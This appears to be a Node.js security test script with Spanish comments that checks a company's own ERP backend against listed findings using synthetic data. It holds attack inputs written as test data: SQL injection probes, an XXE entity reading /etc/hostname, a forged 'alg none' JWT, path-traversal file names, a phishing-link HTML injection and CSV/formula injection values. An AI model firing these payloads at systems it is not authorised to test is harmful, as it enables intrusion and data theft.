// A1 (v8): pruebas dirigidas de los hallazgos SEC-xx contra la pila PROPIA (datos sintéticos).
// Uso: node pruebas.mjs <seed.json> [<log del backend, perfil e2e: los correos quedan en el log>]
// Los ids son los de SEGURIDAD.md (OK-xx = control verificado que funciona).
// Cada prueba imprime: id · resultado (CONFIRMADO / NO REPRODUCE) · evidencia.
import { readFileSync } from 'node:fs';
import { http, login, arr, BASE, PASSWORD } from './lib.mjs';
const seed = JSON.parse(readFileSync(process.argv[2], 'utf8'));
const BACKLOG = process.argv[3] || '/home/claude/a1stack/back.log';
const A = await login(seed.users.ADMIN), B = await login(seed.usersB.ADMIN);
const log = (id, ok, ev) => console.log(`${id}\t${ok ? 'CONFIRMADO' : 'NO REPRODUCE'}\t${ev}`);
const fixedIp = (ip) => ({ 'X-Forwarded-For': ip });
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// SEC-01 DMS: B registra la clave de almacenamiento de un documento de A y lo "analiza".
{
  const keyA = seed.ids.A.docKey;
  const reg = await http('POST', '/dms', { token: B, json: { title: 'robado', documentType: 'CONTRATO', storageUrl: keyA } });
  const an = await http('POST', `/dms/${reg.json?.id}/analyze`, { token: B });
  const fake = await http('POST', '/dms', { token: B, json: { title: 'x', documentType: 'X', storageUrl: `${seed.companies.A}/no-existe.pdf` } });
  const an2 = await http('POST', `/dms/${fake.json?.id}/analyze`, { token: B });
  const listB = await http('GET', '/dms', { token: B });
  log('SEC-01', reg.status === 200 && listB.text.includes(keyA),
    `POST /dms (B, storageUrl=clave de A) -> ${reg.status}; analyze -> ${an.status} ref ${an.json?.message?.match(/referencia (\w+)/)?.[1]}; ` +
    `misma prueba con clave inexistente -> ${an2.status} ref ${an2.json?.message?.match(/referencia (\w+)/)?.[1]} (comparar ambas referencias en el log)`);
}
// OK-RAG Base de conocimiento: B no debe recuperar segmentos de A (filtro por empresa en el vector store).
{
  const r = await http('GET', '/ai/knowledge/search?q=' + encodeURIComponent('clave de bodega politica de precios') + '&max=50', { token: B });
  log('OK-RAG', /SECRETO-A/.test(r.text), `B busca 'clave de bodega' -> ${r.status}, ¿aparece SECRETO-A? ${/SECRETO-A/.test(r.text)}; ¿ve lo suyo? ${/SECRETO-B/.test(r.text)}`);
  const big = await http('GET', '/ai/knowledge/search?q=x&max=2000000000', { token: B });
  log('SEC-20', big.status !== 400, `max=2000000000 -> ${big.status} en ${big.ms} ms (sin tope de max)`);
}
// SEC-02 Correo de invitación con HTML del atacante (registro abierto + razón social sin escapar).
{
  const evil = '<a href="https://phish.example/login">Confirma tu cuenta aquí</a>';
  const reg = await http('POST', '/auth/register', { json: { rut: '76333333-0', razonSocial: evil, adminEmail: 'atacante@a1.test', adminPassword: 'x' } });
  await http('PUT', '/company/profile', { token: reg.token, json: { razonSocial: evil, email: 'atacante@a1.test', logoUrl: "https://x.example/l.png' onerror='alert(1)" } });
  const inv = await http('POST', '/sso/users/invite', { token: reg.token, json: { email: 'victima@a1.test', role: 'USER' } });
  await sleep(1500);
  const mail = readFileSync(BACKLOG, 'utf8').split('[e2e] Correo NO enviado').find((t) => t.includes('victima@a1.test')) || '';
  const found = mail.includes('href="https://phish.example') ? 'sí: ' + mail.slice(0, 220).replace(/\s+/g, ' ') : '';
  log('SEC-02', reg.status === 200 && !!found, `register con razonSocial HTML -> ${reg.status} (contraseña "x" aceptada); invite -> ${inv.status}; correo con <a href=phish.example> sin escapar: ${found || 'no encontrado'}`);
  log('SEC-04', reg.status === 200, `POST /auth/register con adminPassword="x" -> ${reg.status} (sin política de contraseña)`);
}
// SEC-08 Bloqueo de login: un login correcto propio borra el contador de la IP.
{
  const ip = '10.200.0.1', res = [];
  const fail = async () => (await http('POST', '/auth/login', { json: { email: seed.users.AUDITOR, password: 'mala' }, headers: fixedIp(ip), noXff: true })).status;
  const ok = async () => (await http('POST', '/auth/login', { json: { email: seed.usersB.USER, password: PASSWORD }, headers: fixedIp(ip), noXff: true })).status;
  for (let i = 0; i < 4; i++) res.push(await fail());
  res.push(await ok());
  for (let i = 0; i < 4; i++) res.push(await fail());
  const fails = res.filter((s) => s === 401 || s === 400 || s === 422).length;
  log('SEC-08', !res.includes(429) && fails === 8, `secuencia [4 fallos, 1 login propio, 4 fallos] desde la misma IP -> ${res.join(',')} (límite: 5 fallos/15 min)`);
}
// SEC-09 Enumeración de cuentas.
{
  const r1 = await http('POST', '/auth/register', { json: { rut: '76444444-5', razonSocial: 'Z', adminEmail: seed.users.HR, adminPassword: 'Zz123456!' } });
  const r2 = await http('POST', '/sso/users', { token: B, json: { email: seed.users.HR, fullName: 'x', password: 'x', role: 'USER' } });
  const r3 = await http('POST', '/auth/register', { json: { rut: '76111111-6', razonSocial: 'Z', adminEmail: 'nuevo@a1.test', adminPassword: 'Zz123456!' } });
  const t = async (email) => { let s = 0; for (let i = 0; i < 8; i++) s += (await http('POST', '/auth/login', { json: { email, password: 'mala-' + i } })).ms; return Math.round(s / 8); };
  const tNo = await t('no-existe@a1.test'), tSi = await t(seed.users.OPERATIONS);
  log('SEC-09', /ya existe|ya tiene una cuenta/.test(r1.text + r2.text),
    `register con email ajeno -> ${r1.status} "${r1.json?.message}"; B crea usuario con email de A -> ${r2.status} "${r2.json?.message}"; ` +
    `register con RUT de A -> ${r3.status} "${r3.json?.message}"; login promedio: email inexistente ${tNo} ms vs existente ${tSi} ms`);
}
// SEC-10 Sesión: vida del JWT, logout, token alterado.
{
  const l = await http('POST', '/auth/login', { json: { email: seed.users.SALES, password: PASSWORD } });
  const [, p] = l.token.split('.'); const c = JSON.parse(Buffer.from(p, 'base64url').toString());
  const before = (await http('GET', '/auth/me', { token: l.token })).status;
  await http('POST', '/auth/logout', { token: l.token });
  const after = (await http('GET', '/auth/me', { token: l.token })).status;
  const tampered = l.token.split('.').slice(0, 2).join('.') + '.' + 'A'.repeat(43);
  const none = Buffer.from('{"alg":"none"}').toString('base64url') + '.' + p + '.';
  log('SEC-10', (c.exp - c.iat) >= 86400, `vida del token ${(c.exp - c.iat) / 3600} h (sin refresh); /me antes ${before}, tras logout ${after}; firma alterada -> ${(await http('GET', '/auth/me', { token: tampered })).status}; alg none -> ${(await http('GET', '/auth/me', { token: none })).status}; Set-Cookie: ${l.setCookie.replace(/access_token=[^;]+/, 'access_token=<jwt>')}`);
}
// SEC-07 Banca: número de cuenta sin validar que se concatena a la URL de Fintoc.
{
  const r = await http('POST', '/banking/connections', { token: B, json: { bankName: 'X', accountNumber: '../../v1/links?x=' } });
  const s = await http('POST', '/banking/sync', { token: B });
  log('SEC-07', r.status === 200, `connections accountNumber="../../v1/links?x=" -> ${r.status} (aceptado y guardado); sync -> ${s.status} "${s.json?.message?.slice(0, 80)}"`);
}
// SEC-11 Subidas: tipo declarado por el cliente y nombre con rutas.
{
  const f = new FormData();
  f.append('file', new Blob(['<html><script>alert(document.domain)</script></html>'], { type: 'application/pdf' }), 'factura.pdf');
  f.append('documentType', 'X');
  const r = await http('POST', '/dms', { token: A, form: f });
  const k = new FormData();
  k.append('file', new Blob(['texto'], { type: 'text/plain' }), '../../../otra-empresa/x.txt');
  const r2 = await http('POST', '/ai/knowledge', { token: A, form: k });
  log('SEC-11', r.status === 200, `HTML declarado application/pdf en /dms -> ${r.status}; nombre "../../../otra-empresa/x.txt" en /ai/knowledge -> ${r2.status} storageKey=${r2.json?.storageKey}`);
}
// SEC-12 Previred/LRE: separador ';' en el nombre y RUT sin validar (fórmula).
{
  const e = await http('POST', '/payroll/employees', { token: A, json: { rut: '12345678-5', fullName: 'PEREZ;GOMEZ;999999;INYECTADO', baseSalary: 900000, afp: 'Capital', healthSystem: 'FONASA', familyLoads: 0, contractType: 'INDEFINIDO', hireDate: '2026-01-01', gender: 'M', weeklyHours: 44 } });
  await http('POST', '/payroll/periods', { token: A, json: { year: 2026, month: 11 } });
  const c = await http('POST', '/payroll/calculate', { token: A, json: { year: 2026, month: 11 } });
  const pr = await http('POST', '/payroll/previred/export', { token: A, json: { year: 2026, month: 11 } });
  const lre = await http('POST', '/payroll/lre/export', { token: A, json: { year: 2026, month: 11 } });
  const line = pr.buf.toString('latin1').split(/\r?\n/).find((l) => l.includes('INYECTADO')) || '';
  const rutF = await http('POST', '/payroll/employees', { token: A, json: { rut: '=2+5-1', fullName: 'X', baseSalary: 1, afp: 'Capital', healthSystem: 'FONASA' } });
  const lreLine = `RUT con fórmula -> ${rutF.status} ${rutF.json?.message || ''}`;
  log('SEC-12', !!line && line.split(';').length > 105, `empleado con nombre 'PEREZ;GOMEZ;999999;INYECTADO' -> ${e.status}; calcular -> ${c.status}; previred -> ${pr.status}, campos en la línea: ${line ? line.split(';').length : '-'} ` +
    `(${line.slice(0, 60)}); LRE -> ${lre.status}, ${lreLine}`);
}
// SEC-05 IA sin límites: conversaciones y mensajes sin tope ni cuota.
{
  let ok = 0; const t0 = Date.now();
  for (let i = 0; i < 300; i++) if ((await http('POST', '/ai/conversations', { token: A })).status === 200) ok++;
  const conv = seed.ids.A.conversation; const st = [];
  for (let i = 0; i < 20; i++) st.push((await http('POST', `/ai/conversations/${conv}/messages`, { token: A, json: { content: 'x'.repeat(4000) } })).status);
  log('SEC-05', ok === 300 && !st.includes(429), `300 conversaciones nuevas en ${Date.now() - t0} ms -> ${ok} OK; 20 mensajes de 4000 caracteres seguidos -> ${[...new Set(st)].join('/')} (ningún 429)`);
}
// SEC-24 Borrado de producto de A por B (Long secuencial).
{
  const p = await http('POST', '/inventory/products', { token: A, json: { sku: 'SKU-A2', name: 'SECRETO-A2', salePrice: 1, category: 'X', minStock: 1 } });
  const d = await http('DELETE', `/inventory/products/${p.json?.id}`, { token: B });
  const g = await http('GET', `/inventory/products/${p.json?.id}`, { token: A });
  log('SEC-24', g.status !== 200, `B DELETE producto ${p.json?.id} de A -> ${d.status}; A lo lee después -> ${g.status} (204 sin borrar nada: respuesta engañosa)`);
}
// SEC-15 CORS y cabeceras.
{
  const evil = await http('GET', '/auth/me', { token: A, headers: { Origin: 'https://evil.example' } });
  const good = await http('GET', '/auth/me', { token: A, headers: { Origin: 'http://localhost:3210' } });
  const h = good.headers;
  const pick = (n) => h.get(n) ?? '(ausente)';
  log('SEC-15', !h.get('strict-transport-security') || !h.get('content-security-policy'),
    `Origin evil -> ${evil.status} ACAO=${evil.headers.get('access-control-allow-origin') ?? '(ausente)'}; origen permitido ACAO=${pick('access-control-allow-origin')} ACAC=${pick('access-control-allow-credentials')}; ` +
    `X-Content-Type-Options=${pick('x-content-type-options')} X-Frame-Options=${pick('x-frame-options')} HSTS=${pick('strict-transport-security')} CSP=${pick('content-security-policy')} Cache-Control=${pick('cache-control')}`);
}
// SEC-23 Documentación OpenAPI y actuator para cualquier rol.
{
  const u = await login(seed.users.USER);
  const d = await http('GET', '/v3/api-docs', { token: u, base: BASE });
  const s = await http('GET', '/swagger-ui/index.html', { token: u, base: BASE });
  const m = await http('GET', '/actuator/mappings', { token: A, base: BASE });
  const anon = await http('GET', '/actuator/health', { base: BASE });
  log('SEC-23', d.status === 200, `USER /v3/api-docs -> ${d.status} (${d.text.length} bytes); swagger-ui -> ${s.status}; ADMIN /actuator/mappings (perfil dev) -> ${m.status}; anónimo /actuator/health -> ${anon.status} ${anon.text.slice(0, 60)}`);
}
// OK-SQLI Inyección SQL/JPQL: sondas en parámetros de búsqueda (deben responder igual que una búsqueda normal).
{
  const probes = ["' OR '1'='1", "1;SELECT pg_sleep(3)--", "%' UNION SELECT NULL--"];
  const out = [];
  for (const q of probes) { const r = await http('GET', '/pos/products/search?query=' + encodeURIComponent(q), { token: A }); out.push(`${r.status}/${r.ms}ms/${/SECRETO-B/.test(r.text) ? 'FUGA' : 'sin datos ajenos'}`); }
  const r2 = await http('GET', '/accounting/ledger/partners/' + encodeURIComponent("78333333-3' OR '1'='1") + '/movements', { token: B });
  log('OK-SQLI', out.some((x) => x.includes('FUGA')) || /SECRETO-A/.test(r2.text), `pos search: ${out.join(' · ')}; ledger rut inyectado (B) -> ${r2.status} ${/SECRETO-A/.test(r2.text) ? 'FUGA' : 'sin datos de A'}`);
}
// OK-XXE XXE en CAF: un DOCTYPE con entidad externa debe rechazarse.
{
  const xml = '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><AUTORIZACION><CAF version="1.0"><DA><RE>&x;</RE></DA></CAF></AUTORIZACION>';
  const f = new FormData(); f.append('file', new Blob([xml], { type: 'text/xml' }), 'caf.xml');
  const r = await http('POST', '/sii/caf', { token: A, form: f });
  log('OK-XXE', /[a-z0-9]{8,}/.test(r.json?.message || '') && !/DOCTYPE|doctype/.test(r.text), `CAF con DOCTYPE externo -> ${r.status} "${(r.json?.message || r.text).slice(0, 120)}"`);
}
